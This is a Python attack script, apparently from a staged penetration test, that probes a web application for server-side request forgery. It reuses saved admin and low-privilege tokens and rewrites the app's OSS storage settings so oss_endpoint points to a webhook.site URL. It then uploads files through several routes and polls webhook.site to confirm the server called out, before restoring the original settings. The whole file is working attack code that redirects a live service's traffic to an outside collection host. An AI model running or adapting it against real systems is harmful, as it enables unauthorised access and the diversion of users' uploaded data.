#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase26: test OSS storage settings as SSRF entry (storage_type=oss + oss_endpoint -> upload)."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client as bc
PROXY = "http://127.0.0.1:7897"
EV = os.path.join(HERE, "evidence")
WH = json.load(open(os.path.join(EV, "wh_token.json"), encoding="utf-8"))["uuid"]
OUT = os.path.join(EV, "p26_oss_%s.json" % time.strftime("%Y%m%d_%H%M%S"))
admin = open(os.path.join(ROOT, "phase15/admin_token.txt"), encoding="utf-8").read().strip()
low = open(os.path.join(ROOT, "phase19/token_xk5520_p19.txt"), encoding="utf-8").read().strip()
log = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "wh": WH, "steps": []}
def rec(name, r, body=None):
    raw = r.get("body") or b""
    try: j = json.loads(raw.decode("utf-8", "replace"))
    except Exception: j = raw[:400].decode("utf-8", "replace")
    log["steps"].append({"name": name, "req": body, "status": r.get("status"), "ms": r.get("ms"), "resp": j})
    print(name, "->", r.get("status"), json.dumps(j, ensure_ascii=False)[:350], flush=True)
    json.dump(log, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    time.sleep(1.3)
    return j

def setkey(k, v):
    r = bc.send("POST", "/api/settings", token=admin, json_body={"key": k, "value": v}, proxy=PROXY, timeout=25)
    return rec("set_%s" % k, r, {"key": k, "value": v if k not in ("oss_secret_key", "oss_access_key") else "***"})

# 0) snapshot originals
r = bc.send("GET", "/api/settings", token=admin, proxy=PROXY, timeout=25)
d = json.loads((r.get("body") or b"{}").decode("utf-8", "replace")).get("data") or {}
orig = {k: d.get(k, "") for k in ["storage_type", "oss_endpoint", "oss_access_key", "oss_secret_key", "oss_bucket_name", "oss_region"]}
log["orig"] = {k: ("***" if "secret" in k or "access_key" in k else v) for k, v in orig.items()}
print("orig storage_type=%r oss_endpoint=%r bucket=%r" % (orig["storage_type"], orig["oss_endpoint"], orig["oss_bucket_name"]), flush=True)

try:
    setkey("storage_type", "oss")
    setkey("oss_endpoint", "https://webhook.site/%s" % WH)
    setkey("oss_access_key", "p26testkey")
    setkey("oss_secret_key", "p26testsecret")
    setkey("oss_bucket_name", "p26bucket")
    setkey("oss_region", "auto")
    # upload via several routes
    r = bc.send("POST", "/api/files/upload", token=low, files=[("file", "p26probe.txt", "text/plain", b"p26ossprobe\n")], proxy=PROXY, timeout=30)
    rec("low_files_upload_oss", r)
    r = bc.send("POST", "/api/upload", token=low, files=[("file", "p26probe.txt", "text/plain", b"p26ossprobe2\n")], proxy=PROXY, timeout=30)
    rec("low_upload_oss", r)
    r = bc.send("POST", "/api/admin/upload", token=admin, files=[("file", "p26probe.png", "image/png", b"\x89PNG\r\n\x1a\np26")], proxy=PROXY, timeout=30)
    rec("admin_admin_upload_oss", r)
    # check webhook requests
    for hdrs in ({"Api-Key": WH}, {}):
        rr = bc.send("GET", "https://webhook.site/token/%s/requests?sorting=newest" % WH, headers=hdrs, proxy=PROXY, timeout=25, base="")
        raw = rr.get("body") or b""
        print("webhook list (hdr=%s) -> %s %s" % (bool(hdrs), rr.get("status"), raw[:200].decode("utf-8", "replace")), flush=True)
        if rr.get("status") == 200:
            log["wh_requests"] = json.loads(raw.decode("utf-8", "replace"))
            break
        time.sleep(1.3)
finally:
    # restore
    for k in ["oss_endpoint", "oss_access_key", "oss_secret_key", "oss_bucket_name", "oss_region", "storage_type"]:
        setkey(k, orig[k])
    print("restored", flush=True)
print("saved", OUT)
